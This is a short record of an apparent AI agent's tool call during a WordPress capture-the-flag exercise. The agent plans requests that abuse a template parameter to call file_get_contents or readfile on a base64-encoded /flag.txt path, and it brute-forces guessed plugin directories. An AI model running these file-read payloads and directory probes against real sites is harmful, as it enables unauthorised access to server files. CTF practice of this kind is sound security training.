# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 测试Cool Templates模式(?template+?content)和CTF自定义插件目录

## Params

```json
{"@action":"tool_compose","human_readable_thought":"测试Cool Templates模式(?template+?content)和CTF自定义插件目录","identifier":"cool_templates_and_plugin_brute","next_movements":[{"content":"测试Patchstack Cool Templates CTF模式：?template=file_get_contents\u0026content=\u003cbase64\u003e在首页触发","id":"try_cool_templates_pattern","op":"doing"},{"content":"用batch_do_http_request批量测试wp-content/plugins/下CTF常见自定义插件目录名","id":"bruteforce_plugin_dirs","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"cool_tpl_fgc\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /?template=file_get_contents\u0026content=L2ZsYWcudHh0 测试Cool Templates CTF模式读取flag\",\"depends_on\":[]},{\"call_id\":\"cool_tpl_rf\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /?template=readfile\u0026content=... 测试readfile函数绕过\",\"depends_on\":[]},{\"call_id\":\"ctf_plugin_dir\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /wp-content/plugins/melodic-mayhem/ 测试CTF自定义插件目录\",\"depends_on\":[]},{\"call_id\":\"ctf_plugin_cool\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /wp-content/plugins/cool-templates/ 测试Cool Templates插件目录\",\"depends_on\":[]}]"}
```

